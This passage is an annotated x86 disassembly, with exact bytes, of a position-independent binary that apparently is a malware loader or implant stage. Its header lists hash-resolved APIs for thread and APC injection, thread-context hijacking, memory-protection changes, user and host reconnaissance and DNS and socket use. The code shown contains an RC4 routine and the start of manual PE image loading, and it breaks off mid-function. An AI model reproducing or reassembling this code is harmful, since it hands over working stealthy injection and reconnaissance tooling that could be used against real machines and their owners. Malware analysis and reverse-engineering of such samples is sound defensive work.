; reference disassembly of 33_stage_core_rtl_x86.bin (x86, 11024 bytes)
;==============================================================================
; entry point: 0x00000000
; API resolver: 0xfa0; module lookup: 0x10b0; name hash: 0x15b0
; code range: 0x0000..0x2b00; trailing data: 0x2b00..0x2b10 (16 bytes)
; sha256: f8782bf3aeae0e78348bf9e9989df951076bd85ea596316a21b0b7777e9e39a2
; API hashes observed in this module:
;   0x7d7f8ad8  RtlInitializeResource
;   0xd91c3f58  NtCreateThreadEx
;   0x5b702c37  NtAlertResumeThread
;   0xede63211  QueueUserAPC
;   0xc80d1dce  NtQueueApcThread
;   0x5056e39f  NtGetContextThread
;   0xd3f495eb  NtSetContextThread
;   0x5bf85008  GetThreadContext
;   0x628ee626  SetThreadContext
;   0x26d8a9e4  GetSystemTimeAsFileTime
;   0x2be62485  LoadLibraryExA
;   0xd811ed97  RtlAllocateHeap
;   0xce1f3910  NtProtectVirtualMemory
;   0x6e2a0952  NtFlushInstructionCache
;   0x7cd38ecb  RtlFreeHeap
;   0x451b6c4c  LdrGetDllHandleEx
;   0x12e6f825  LdrGetProcedureAddress
;   0x45fdbaf4  RtlExitUserThread
;   0xfe6e3d5a  [module] kernel32.dll
;   0xcff37e2f  [module] kernelbase.dll
;   0x0007c671  CreateThread
;   0xc5185ab8  unresolved API hash (used with export resolver)
;   0x1eb88720  GetEnvironmentStringsA
;   0x218882e6  FreeEnvironmentStringsA
;   0xe1d4e82b  GetComputerNameExA
;   0x81b69007  GetUserNameA
;   0xf9ca48e2  DnsQuery_A
;   0x1d49c73a  DnsFree
;   0x5470cdbf  WSAStartup
;   0x2d595d7c  WSACleanup
;   0x33aefb42  gethostbyname
;   0xc8fb9a2c  inet_ntoa
;   0xdf411511  NtAllocateVirtualMemory
;==============================================================================
; --- entry point (position independent) ---
00000000: 51                         push ecx
00000001: 52                         push edx
00000002: 57                         push edi
00000003: 56                         push esi
00000004: e8 07 16 00 00             call 0x1610
00000009: 5f                         pop edi
0000000a: 5f                         pop edi
0000000b: 59                         pop ecx
0000000c: 5a                         pop edx
0000000d: 50                         push eax
0000000e: 57                         push edi
0000000f: 51                         push ecx
00000010: 52                         push edx
00000011: e8 fa 15 00 00             call 0x1610
00000016: 59                         pop ecx
00000017: 59                         pop ecx
00000018: 5a                         pop edx
00000019: 5e                         pop esi
0000001a: 52                         push edx
0000001b: 56                         push esi
0000001c: 51                         push ecx
0000001d: 50                         push eax
0000001e: e8 dd 16 00 00             call 0x1700
00000023: 8b 44 24 1c                mov eax, dword ptr [esp + 0x1c]
00000027: e8 59 00 00 00             call 0x85
0000002c: c3                         ret
0000002d: 8b 44 24 10                mov eax, dword ptr [esp + 0x10]
00000031: e8 43 00 00 00             call 0x79
00000036: c3                         ret
00000037: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
0000003b: e8 3f 00 00 00             call 0x7f
00000040: c3                         ret
00000041: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
00000045: e8 41 00 00 00             call 0x8b
0000004a: c3                         ret
0000004b: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
0000004f: e8 2b 00 00 00             call 0x7f
00000054: c3                         ret
00000055: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
00000059: e8 15 00 00 00             call 0x73
0000005e: c3                         ret
0000005f: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
00000063: e8 0b 00 00 00             call 0x73
00000068: c3                         ret
00000069: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
0000006d: e8 01 00 00 00             call 0x73
00000072: c3                         ret
00000073: 89 e2                      mov edx, esp
00000075: ff 64 24 14                jmp dword ptr [esp + 0x14]
00000079: 89 e2                      mov edx, esp
0000007b: ff 64 24 18                jmp dword ptr [esp + 0x18]
0000007f: 89 e2                      mov edx, esp
00000081: ff 64 24 20                jmp dword ptr [esp + 0x20]
00000085: 89 e2                      mov edx, esp
00000087: ff 64 24 24                jmp dword ptr [esp + 0x24]
0000008b: 89 e2                      mov edx, esp
0000008d: ff 64 24 38                jmp dword ptr [esp + 0x38]
00000091: 8b 04 24                   mov eax, dword ptr [esp]
00000094: c3                         ret
00000095: 8b 5c 24 08                mov ebx, dword ptr [esp + 8]
00000099: 8b 43 08                   mov eax, dword ptr [ebx + 8]
0000009c: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000000a0: 31 c0                      xor eax, eax
000000a2: 89 44 24 08                mov dword ptr [esp + 8], eax
000000a6: 8b 43 04                   mov eax, dword ptr [ebx + 4]
000000a9: 89 44 24 04                mov dword ptr [esp + 4], eax
000000ad: 8b 03                      mov eax, dword ptr [ebx]
000000af: ff e0                      jmp eax
000000b1: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000b3: 90                         nop
000000b4: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000b6: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000b8: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000ba: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000bc: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000be: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000c0: 55                         push ebp
000000c1: 31 c0                      xor eax, eax
000000c3: 57                         push edi
000000c4: 56                         push esi
000000c5: 53                         push ebx
000000c6: 81 ec 10 01 00 00          sub esp, 0x110
000000cc: 8b ac 24 30 01 00 00       mov ebp, dword ptr [esp + 0x130]
000000d3: 8d 74 24 10                lea esi, [esp + 0x10]
000000d7: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000000de: 66 90                      nop   ; GAS-encoding override (exact bytes)
000000e0: 88 04 06                   mov byte ptr [esi + eax], al
000000e3: 83 c0 01                   add eax, 1
000000e6: 3d 00 01 00 00             cmp eax, 0x100
000000eb: 75 f3                      jne 0xe0
000000ed: 31 db                      xor ebx, ebx
000000ef: 31 c9                      xor ecx, ecx
000000f1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000000f8: 89 c8                      mov eax, ecx
000000fa: 0f b6 3c 0e                movzx edi, byte ptr [esi + ecx]
000000fe: 99                         cdq
000000ff: f7 bc 24 34 01 00 00       idiv dword ptr [esp + 0x134]
00000106: 89 f8                      mov eax, edi
00000108: 02 44 15 00                add al, byte ptr [ebp + edx]
0000010c: 01 c3                      add ebx, eax
0000010e: 0f b6 db                   movzx ebx, bl
00000111: 8d 04 1e                   lea eax, [esi + ebx]
00000114: 0f b6 10                   movzx edx, byte ptr [eax]
00000117: 88 14 0e                   mov byte ptr [esi + ecx], dl
0000011a: 89 fa                      mov edx, edi
0000011c: 83 c1 01                   add ecx, 1
0000011f: 88 10                      mov byte ptr [eax], dl
00000121: 81 f9 00 01 00 00          cmp ecx, 0x100
00000127: 75 cf                      jne 0xf8
00000129: 8b 84 24 2c 01 00 00       mov eax, dword ptr [esp + 0x12c]
00000130: 89 34 24                   mov dword ptr [esp], esi
00000133: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000137: 8b 84 24 24 01 00 00       mov eax, dword ptr [esp + 0x124]
0000013e: 89 44 24 08                mov dword ptr [esp + 8], eax
00000142: 8b 84 24 28 01 00 00       mov eax, dword ptr [esp + 0x128]
00000149: 89 44 24 04                mov dword ptr [esp + 4], eax
0000014d: e8 0e 00 00 00             call 0x160
00000152: 81 c4 10 01 00 00          add esp, 0x110
00000158: 5b                         pop ebx
00000159: 5e                         pop esi
0000015a: 5f                         pop edi
0000015b: 5d                         pop ebp
0000015c: c3                         ret
0000015d: 90                         nop
0000015e: 90                         nop
0000015f: 90                         nop
00000160: 55                         push ebp
00000161: 57                         push edi
00000162: 56                         push esi
00000163: 53                         push ebx
00000164: 83 ec 04                   sub esp, 4
00000167: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
0000016b: 8b 7c 24 18                mov edi, dword ptr [esp + 0x18]
0000016f: 85 c0                      test eax, eax
00000171: 74 51                      je 0x1c4
00000173: 31 c9                      xor ecx, ecx
00000175: 31 db                      xor ebx, ebx
00000177: 31 d2                      xor edx, edx
00000179: 89 0c 24                   mov dword ptr [esp], ecx
0000017c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000180: 83 c3 01                   add ebx, 1
00000183: 0f b6 0c 24                movzx ecx, byte ptr [esp]
00000187: 0f b6 db                   movzx ebx, bl
0000018a: 8d 34 1f                   lea esi, [edi + ebx]
0000018d: 0f b6 06                   movzx eax, byte ptr [esi]
00000190: 01 c1                      add ecx, eax
00000192: 0f b6 c9                   movzx ecx, cl
00000195: 8d 2c 0f                   lea ebp, [edi + ecx]
00000198: 89 0c 24                   mov dword ptr [esp], ecx
0000019b: 0f b6 4d 00                movzx ecx, byte ptr [ebp]
0000019f: 88 0e                      mov byte ptr [esi], cl
000001a1: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
000001a5: 88 45 00                   mov byte ptr [ebp], al
000001a8: 02 06                      add al, byte ptr [esi]
000001aa: 8b 74 24 20                mov esi, dword ptr [esp + 0x20]
000001ae: 0f b6 c0                   movzx eax, al
000001b1: 0f b6 04 07                movzx eax, byte ptr [edi + eax]
000001b5: 32 04 16                   xor al, byte ptr [esi + edx]
000001b8: 88 04 11                   mov byte ptr [ecx + edx], al
000001bb: 83 c2 01                   add edx, 1
000001be: 3b 54 24 24                cmp edx, dword ptr [esp + 0x24]
000001c2: 75 bc                      jne 0x180
000001c4: 83 c4 04                   add esp, 4
000001c7: 5b                         pop ebx
000001c8: 5e                         pop esi
000001c9: 5f                         pop edi
000001ca: 5d                         pop ebp
000001cb: c3                         ret
000001cc: 90                         nop
000001cd: 90                         nop
000001ce: 90                         nop
000001cf: 90                         nop
000001d0: 55                         push ebp
000001d1: 31 c9                      xor ecx, ecx
000001d3: 57                         push edi
000001d4: 56                         push esi
000001d5: 53                         push ebx
000001d6: 8b 74 24 14                mov esi, dword ptr [esp + 0x14]
000001da: 31 db                      xor ebx, ebx
000001dc: 8b 6c 24 18                mov ebp, dword ptr [esp + 0x18]
000001e0: 89 c8                      mov eax, ecx
000001e2: 0f b6 3c 0e                movzx edi, byte ptr [esi + ecx]
000001e6: 99                         cdq
000001e7: f7 7c 24 1c                idiv dword ptr [esp + 0x1c]
000001eb: 89 f8                      mov eax, edi
000001ed: 02 44 15 00                add al, byte ptr [ebp + edx]
000001f1: 01 c3                      add ebx, eax
000001f3: 0f b6 db                   movzx ebx, bl
000001f6: 8d 04 1e                   lea eax, [esi + ebx]
000001f9: 0f b6 10                   movzx edx, byte ptr [eax]
000001fc: 88 14 0e                   mov byte ptr [esi + ecx], dl
000001ff: 89 fa                      mov edx, edi
00000201: 83 c1 01                   add ecx, 1
00000204: 88 10                      mov byte ptr [eax], dl
00000206: 81 f9 00 01 00 00          cmp ecx, 0x100
0000020c: 75 d2                      jne 0x1e0
0000020e: 5b                         pop ebx
0000020f: 5e                         pop esi
00000210: 5f                         pop edi
00000211: 5d                         pop ebp
00000212: c3                         ret
00000213: 90                         nop
00000214: 90                         nop
00000215: 90                         nop
00000216: 90                         nop
00000217: 90                         nop
00000218: 90                         nop
00000219: 90                         nop
0000021a: 90                         nop
0000021b: 90                         nop
0000021c: 90                         nop
0000021d: 90                         nop
0000021e: 90                         nop
0000021f: 90                         nop
00000220: 53                         push ebx
00000221: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
00000225: 31 c0                      xor eax, eax
00000227: 8b 4c 24 08                mov ecx, dword ptr [esp + 8]
0000022b: 85 db                      test ebx, ebx
0000022d: 75 09                      jne 0x238
0000022f: 89 cb                      mov ebx, ecx
00000231: b8 20 00 00 00             mov eax, 0x20
00000236: 31 c9                      xor ecx, ecx
00000238: f7 c3 00 00 ff ff          test ebx, 0xffff0000
0000023e: 75 0a                      jne 0x24a
00000240: 0f a4 cb 10                shld ebx, ecx, 0x10
00000244: 83 c0 10                   add eax, 0x10
00000247: c1 e1 10                   shl ecx, 0x10
0000024a: f7 c3 00 00 00 ff          test ebx, 0xff000000
00000250: 75 0a                      jne 0x25c
00000252: 0f a4 cb 08                shld ebx, ecx, 8
00000256: 83 c0 08                   add eax, 8
00000259: c1 e1 08                   shl ecx, 8
0000025c: f7 c3 00 00 00 f0          test ebx, 0xf0000000
00000262: 75 0a                      jne 0x26e
00000264: 0f a4 cb 04                shld ebx, ecx, 4
00000268: 83 c0 04                   add eax, 4
0000026b: c1 e1 04                   shl ecx, 4
0000026e: f7 c3 00 00 00 c0          test ebx, 0xc0000000
00000274: 75 07                      jne 0x27d
00000276: 83 c0 02                   add eax, 2
00000279: 0f a4 cb 02                shld ebx, ecx, 2
0000027d: 89 da                      mov edx, ebx
0000027f: 5b                         pop ebx
00000280: f7 d2                      not edx
00000282: c1 ea 1f                   shr edx, 0x1f
00000285: 01 d0                      add eax, edx
00000287: c3                         ret
00000288: 90                         nop
00000289: 90                         nop
0000028a: 90                         nop
0000028b: 90                         nop
0000028c: 90                         nop
0000028d: 90                         nop
0000028e: 90                         nop
0000028f: 90                         nop
00000290: 55                         push ebp
00000291: 57                         push edi
00000292: 31 ff                      xor edi, edi
00000294: 56                         push esi
00000295: 53                         push ebx
00000296: 83 ec 2c                   sub esp, 0x2c
00000299: 8b 6c 24 44                mov ebp, dword ptr [esp + 0x44]
0000029d: 8b 44 24 4c                mov eax, dword ptr [esp + 0x4c]
000002a1: c7 44 24 1c 00 00 00 00    mov dword ptr [esp + 0x1c], 0
000002a9: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
000002b1: 89 ea                      mov edx, ebp
000002b3: 89 c3                      mov ebx, eax
000002b5: c1 e8 1f                   shr eax, 0x1f
000002b8: c1 ea 1f                   shr edx, 0x1f
000002bb: 89 c6                      mov esi, eax
000002bd: f7 d8                      neg eax
000002bf: 89 54 24 18                mov dword ptr [esp + 0x18], edx
000002c3: 89 fa                      mov edx, edi
000002c5: 83 d2 00                   adc edx, 0
000002c8: 89 44 24 20                mov dword ptr [esp + 0x20], eax
000002cc: 8b 4c 24 20                mov ecx, dword ptr [esp + 0x20]
000002d0: f7 da                      neg edx
000002d2: 33 4c 24 48                xor ecx, dword ptr [esp + 0x48]
000002d6: 89 54 24 24                mov dword ptr [esp + 0x24], edx
000002da: 89 c8                      mov eax, ecx
000002dc: 8b 4c 24 24                mov ecx, dword ptr [esp + 0x24]
000002e0: 31 d9                      xor ecx, ebx
000002e2: 01 f0                      add eax, esi
000002e4: 8b 74 24 18                mov esi, dword ptr [esp + 0x18]
000002e8: 89 ca                      mov edx, ecx
000002ea: 8b 4c 24 40                mov ecx, dword ptr [esp + 0x40]
000002ee: 89 44 24 08                mov dword ptr [esp + 8], eax
000002f2: 11 fa                      adc edx, edi
000002f4: 8b 7c 24 1c                mov edi, dword ptr [esp + 0x1c]
000002f8: f7 de                      neg esi
000002fa: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
000002fe: 83 d7 00                   adc edi, 0
00000301: 31 f1                      xor ecx, esi
00000303: f7 df                      neg edi
00000305: 89 c8                      mov eax, ecx
00000307: 31 ef                      xor edi, ebp
00000309: 03 44 24 18                add eax, dword ptr [esp + 0x18]
0000030d: 89 fa                      mov edx, edi
0000030f: 13 54 24 1c                adc edx, dword ptr [esp + 0x1c]
00000313: 89 04 24                   mov dword ptr [esp], eax
00000316: 31 eb                      xor ebx, ebp
00000318: 89 54 24 04                mov dword ptr [esp + 4], edx
0000031c: c1 eb 1f                   shr ebx, 0x1f
0000031f: 89 df                      mov edi, ebx
00000321: e8 2a 00 00 00             call 0x350
00000326: 89 54 24 18                mov dword ptr [esp + 0x18], edx
0000032a: 31 d2                      xor edx, edx
0000032c: 89 c6                      mov esi, eax
0000032e: f7 df                      neg edi
00000330: 89 d5                      mov ebp, edx
00000332: 89 d8                      mov eax, ebx
00000334: 83 d5 00                   adc ebp, 0
00000337: 31 fe                      xor esi, edi
00000339: 89 f1                      mov ecx, esi
0000033b: 8b 74 24 18                mov esi, dword ptr [esp + 0x18]
0000033f: f7 dd                      neg ebp
00000341: 31 ee                      xor esi, ebp
00000343: 01 c8                      add eax, ecx
00000345: 11 f2                      adc edx, esi
00000347: 83 c4 2c                   add esp, 0x2c
0000034a: 5b                         pop ebx
0000034b: 5e                         pop esi
0000034c: 5f                         pop edi
0000034d: 5d                         pop ebp
0000034e: c3                         ret
0000034f: 90                         nop
00000350: 55                         push ebp
00000351: 57                         push edi
00000352: 56                         push esi
00000353: 53                         push ebx
00000354: 83 ec 44                   sub esp, 0x44
00000357: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
0000035b: 8b 54 24 5c                mov edx, dword ptr [esp + 0x5c]
0000035f: 8b 4c 24 60                mov ecx, dword ptr [esp + 0x60]
00000363: 8b 5c 24 64                mov ebx, dword ptr [esp + 0x64]
00000367: 89 44 24 08                mov dword ptr [esp + 8], eax
0000036b: 39 c8                      cmp eax, ecx
0000036d: 89 d0                      mov eax, edx
0000036f: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00000373: 19 d8                      sbb eax, ebx
00000375: 89 4c 24 18                mov dword ptr [esp + 0x18], ecx
00000379: 89 5c 24 1c                mov dword ptr [esp + 0x1c], ebx
0000037d: 0f 82 95 01 00 00          jb 0x518
00000383: 8b 6c 24 1c                mov ebp, dword ptr [esp + 0x1c]
00000387: 8b 7c 24 18                mov edi, dword ptr [esp + 0x18]
0000038b: 85 ed                      test ebp, ebp
0000038d: 75 51                      jne 0x3e0
0000038f: 85 ff                      test edi, edi
00000391: 0f 84 b1 01 00 00          je 0x548
00000397: 83 7c 24 18 01             cmp dword ptr [esp + 0x18], 1
0000039c: 0f 84 ce 01 00 00          je 0x570
000003a2: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
000003a6: 85 c0                      test eax, eax
000003a8: 75 36                      jne 0x3e0
000003aa: 8b 74 24 68                mov esi, dword ptr [esp + 0x68]
000003ae: 8b 4c 24 08                mov ecx, dword ptr [esp + 8]
000003b2: 8b 5c 24 18                mov ebx, dword ptr [esp + 0x18]
000003b6: 85 f6                      test esi, esi
000003b8: 74 13                      je 0x3cd
000003ba: 89 c8                      mov eax, ecx
000003bc: 31 d2                      xor edx, edx
000003be: f7 f3                      div ebx
000003c0: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
000003c4: c7 40 04 00 00 00 00       mov dword ptr [eax + 4], 0
000003cb: 89 10                      mov dword ptr [eax], edx
000003cd: 89 c8                      mov eax, ecx
000003cf: 31 d2                      xor edx, edx
000003d1: f7 f3                      div ebx
000003d3: 31 db                      xor ebx, ebx
000003d5: 89 c1                      mov ecx, eax
000003d7: e9 2b 01 00 00             jmp 0x507
000003dc: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000003e0: 8b 54 24 1c                mov edx, dword ptr [esp + 0x1c]
000003e4: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
000003e8: 89 54 24 04                mov dword ptr [esp + 4], edx
000003ec: 89 04 24                   mov dword ptr [esp], eax
000003ef: e8 2c fe ff ff             call 0x220
000003f4: 8b 7c 24 08                mov edi, dword ptr [esp + 8]
000003f8: 8b 6c 24 0c                mov ebp, dword ptr [esp + 0xc]
000003fc: 89 c3                      mov ebx, eax
000003fe: 89 3c 24                   mov dword ptr [esp], edi
00000401: 89 ee                      mov esi, ebp
00000403: 89 6c 24 04                mov dword ptr [esp + 4], ebp
00000407: e8 14 fe ff ff             call 0x220
0000040c: 89 c2                      mov edx, eax
0000040e: 8d 43 01                   lea eax, [ebx + 1]
00000411: 89 fb                      mov ebx, edi
00000413: 29 d0                      sub eax, edx
00000415: 31 d2                      xor edx, edx
00000417: 89 c1                      mov ecx, eax
00000419: 0f ad eb                   shrd ebx, ebp, cl
0000041c: d3 ee                      shr esi, cl
0000041e: a8 20                      test al, 0x20
00000420: b9 40 00 00 00             mov ecx, 0x40
00000425: 0f 45 de                   cmovne ebx, esi
00000428: 0f 45 f2                   cmovne esi, edx
0000042b: 29 c1                      sub ecx, eax
0000042d: 31 d2                      xor edx, edx
0000042f: 0f a5 fd                   shld ebp, edi, cl
00000432: d3 e7                      shl edi, cl
00000434: f6 c1 20                   test cl, 0x20
00000437: 0f 45 ef                   cmovne ebp, edi
0000043a: 0f 45 fa                   cmovne edi, edx
0000043d: 8d 50 ff                   lea edx, [eax - 1]
00000440: 89 7c 24 08                mov dword ptr [esp + 8], edi
00000444: 89 6c 24 0c                mov dword ptr [esp + 0xc], ebp
00000448: 84 c0                      test al, al
0000044a: 0f 8e 18 01 00 00          jle 0x568
00000450: 8b 7c 24 18                mov edi, dword ptr [esp + 0x18]
00000454: 8b 6c 24 1c                mov ebp, dword ptr [esp + 0x1c]
00000458: 83 c7 ff                   add edi, -1
0000045b: 83 d5 ff                   adc ebp, -1
0000045e: 89 7c 24 20                mov dword ptr [esp + 0x20], edi
00000462: 31 c0                      xor eax, eax
00000464: 89 6c 24 24                mov dword ptr [esp + 0x24], ebp
00000468: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000046f: 90                         nop
00000470: 0f a4 de 01                shld esi, ebx, 1
00000474: 01 db                      add ebx, ebx
00000476: 83 e0 01                   and eax, 1
00000479: 89 d9                      mov ecx, ebx
0000047b: 89 f3                      mov ebx, esi
0000047d: 8b 74 24 0c                mov esi, dword ptr [esp + 0xc]
00000481: 89 dd                      mov ebp, ebx
00000483: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
00000487: c1 ee 1f                   shr esi, 0x1f
0000048a: 09 ce                      or esi, ecx
0000048c: 8b 4c 24 08                mov ecx, dword ptr [esp + 8]
00000490: 89 f7                      mov edi, esi
00000492: 0f a4 cb 01                shld ebx, ecx, 1
00000496: 01 c9                      add ecx, ecx
00000498: 09 c8                      or eax, ecx
0000049a: 8b 4c 24 20                mov ecx, dword ptr [esp + 0x20]
0000049e: 89 5c 24 0c                mov dword ptr [esp + 0xc], ebx
000004a2: 8b 5c 24 24                mov ebx, dword ptr [esp + 0x24]
000004a6: 89 44 24 08                mov dword ptr [esp + 8], eax
000004aa: 39 f1                      cmp ecx, esi
000004ac: 8b 74 24 1c                mov esi, dword ptr [esp + 0x1c]
000004b0: 19 eb                      sbb ebx, ebp
000004b2: 89 d8                      mov eax, ebx
000004b4: 8b 5c 24 18                mov ebx, dword ptr [esp + 0x18]
000004b8: c1 f8 1f                   sar eax, 0x1f
000004bb: 89 d9                      mov ecx, ebx
000004bd: 21 c6                      and esi, eax
000004bf: 89 fb                      mov ebx, edi
000004c1: 21 c1                      and ecx, eax
000004c3: 89 74 24 14                mov dword ptr [esp + 0x14], esi
000004c7: 89 ee                      mov esi, ebp
000004c9: 89 4c 24 10                mov dword ptr [esp + 0x10], ecx
000004cd: 2b 5c 24 10                sub ebx, dword ptr [esp + 0x10]
000004d1: 1b 74 24 14                sbb esi, dword ptr [esp + 0x14]
000004d5: 83 ea 01                   sub edx, 1
000004d8: 80 fa ff                   cmp dl, 0xff
000004db: 75 93                      jne 0x470
000004dd: 83 e0 01                   and eax, 1
000004e0: 89 c2                      mov edx, eax
000004e2: 8b 4c 24 68                mov ecx, dword ptr [esp + 0x68]
000004e6: 85 c9                      test ecx, ecx
000004e8: 74 09                      je 0x4f3
000004ea: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
000004ee: 89 18                      mov dword ptr [eax], ebx
000004f0: 89 70 04                   mov dword ptr [eax + 4], esi
000004f3: 8b 74 24 08                mov esi, dword ptr [esp + 8]
000004f7: 8b 7c 24 0c                mov edi, dword ptr [esp + 0xc]
000004fb: 0f a4 f7 01                shld edi, esi, 1
000004ff: 01 f6                      add esi, esi
00000501: 09 f2                      or edx, esi
00000503: 89 fb                      mov ebx, edi
00000505: 89 d1                      mov ecx, edx
00000507: 83 c4 44                   add esp, 0x44
0000050a: 89 da                      mov edx, ebx
0000050c: 89 c8                      mov eax, ecx
0000050e: 5b                         pop ebx
0000050f: 5e                         pop esi
00000510: 5f                         pop edi
00000511: 5d                         pop ebp
00000512: c3                         ret
00000513: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000517: 90                         nop
00000518: 8b 6c 24 68                mov ebp, dword ptr [esp + 0x68]
0000051c: 31 c9                      xor ecx, ecx
0000051e: 31 db                      xor ebx, ebx
00000520: 85 ed                      test ebp, ebp
00000522: 74 e3                      je 0x507
00000524: 8b 7c 24 68                mov edi, dword ptr [esp + 0x68]
00000528: 8b 44 24 08                mov eax, dword ptr [esp + 8]
0000052c: 8b 54 24 0c                mov edx, dword ptr [esp + 0xc]
00000530: 89 07                      mov dword ptr [edi], eax
00000532: 89 c8                      mov eax, ecx
00000534: 89 57 04                   mov dword ptr [edi + 4], edx
00000537: 83 c4 44                   add esp, 0x44
0000053a: 89 da                      mov edx, ebx
0000053c: 5b                         pop ebx
0000053d: 5e                         pop esi
0000053e: 5f                         pop edi
0000053f: 5d                         pop ebp
00000540: c3                         ret
00000541: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000548: c6 44 24 3f 00             mov byte ptr [esp + 0x3f], 0
0000054d: b8 01 00 00 00             mov eax, 1
00000552: 0f be 4c 24 3f             movsx ecx, byte ptr [esp + 0x3f]
00000557: 99                         cdq
00000558: f7 f9                      idiv ecx
0000055a: 88 44 24 3f                mov byte ptr [esp + 0x3f], al
0000055e: e9 3f fe ff ff             jmp 0x3a2
00000563: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000567: 90                         nop
00000568: 31 d2                      xor edx, edx
0000056a: e9 73 ff ff ff             jmp 0x4e2
0000056f: 90                         nop
00000570: 8b 7c 24 68                mov edi, dword ptr [esp + 0x68]
00000574: 8b 4c 24 08                mov ecx, dword ptr [esp + 8]
00000578: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
0000057c: 85 ff                      test edi, edi
0000057e: 74 87                      je 0x507
00000580: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
00000584: c7 00 00 00 00 00          mov dword ptr [eax], 0
0000058a: c7 40 04 00 00 00 00       mov dword ptr [eax + 4], 0
00000591: e9 71 ff ff ff             jmp 0x507
00000596: 90                         nop
00000597: 90                         nop
00000598: 90                         nop
00000599: 90                         nop
0000059a: 90                         nop
0000059b: 90                         nop
0000059c: 90                         nop
0000059d: 90                         nop
0000059e: 90                         nop
0000059f: 90                         nop
000005a0: 55                         push ebp
000005a1: 57                         push edi
000005a2: 56                         push esi
000005a3: 53                         push ebx
000005a4: 83 ec 6c                   sub esp, 0x6c
000005a7: 8b 9c 24 80 00 00 00       mov ebx, dword ptr [esp + 0x80]
000005ae: c7 44 24 44 00 00 00 00    mov dword ptr [esp + 0x44], 0
000005b6: c7 44 24 48 00 00 00 00    mov dword ptr [esp + 0x48], 0
000005be: 8b 83 1c 01 00 00          mov eax, dword ptr [ebx + 0x11c]
000005c4: c7 44 24 4c 00 00 00 00    mov dword ptr [esp + 0x4c], 0
000005cc: 8b 68 3c                   mov ebp, dword ptr [eax + 0x3c]
000005cf: 89 c7                      mov edi, eax
000005d1: 89 44 24 38                mov dword ptr [esp + 0x38], eax
000005d5: 01 c5                      add ebp, eax
000005d7: 8b 45 50                   mov eax, dword ptr [ebp + 0x50]
000005da: c7 44 24 04 4c 00 00 00    mov dword ptr [esp + 4], 0x4c
000005e2: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
000005e9: 89 6c 24 34                mov dword ptr [esp + 0x34], ebp
000005ed: 89 44 24 50                mov dword ptr [esp + 0x50], eax
000005f1: e8 1a 10 00 00             call 0x1610
000005f6: 89 c6                      mov esi, eax
000005f8: 8b 83 10 01 00 00          mov eax, dword ptr [ebx + 0x110]
000005fe: 89 46 0c                   mov dword ptr [esi + 0xc], eax
00000601: 8b 03                      mov eax, dword ptr [ebx]
00000603: 89 46 40                   mov dword ptr [esi + 0x40], eax
00000606: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000609: 89 46 44                   mov dword ptr [esi + 0x44], eax
0000060c: 8b 43 08                   mov eax, dword ptr [ebx + 8]
0000060f: 89 46 48                   mov dword ptr [esi + 0x48], eax
00000612: 8d 44 24 50                lea eax, [esp + 0x50]
00000616: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000061a: 8d 44 24 4c                lea eax, [esp + 0x4c]
0000061e: 89 44 24 08                mov dword ptr [esp + 8], eax
00000622: 8d 44 24 48                lea eax, [esp + 0x48]
00000626: 89 44 24 04                mov dword ptr [esp + 4], eax
0000062a: 8d 44 24 44                lea eax, [esp + 0x44]
0000062e: 89 04 24                   mov dword ptr [esp], eax
00000631: 89 74 24 14                mov dword ptr [esp + 0x14], esi
00000635: 89 5c 24 10                mov dword ptr [esp + 0x10], ebx
00000639: e8 62 1b 00 00             call 0x21a0
0000063e: 8b 45 54                   mov eax, dword ptr [ebp + 0x54]
00000641: 89 7c 24 04                mov dword ptr [esp + 4], edi
00000645: 89 44 24 08                mov dword ptr [esp + 8], eax
00000649: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
0000064d: 89 04 24                   mov dword ptr [esp], eax
00000650: e8 3b 1d 00 00             call 0x2390
00000655: 0f b7 45 14                movzx eax, word ptr [ebp + 0x14]
00000659: 8d 7c 05 18                lea edi, [ebp + eax + 0x18]
0000065d: 0f b7 45 06                movzx eax, word ptr [ebp + 6]
00000661: 85 c0                      test eax, eax
00000663: 74 44                      je 0x6a9
00000665: 8d 68 ff                   lea ebp, [eax - 1]
00000668: 89 9c 24 80 00 00 00       mov dword ptr [esp + 0x80], ebx
0000066f: 89 eb                      mov ebx, ebp
00000671: 8b 6c 24 38                mov ebp, dword ptr [esp + 0x38]
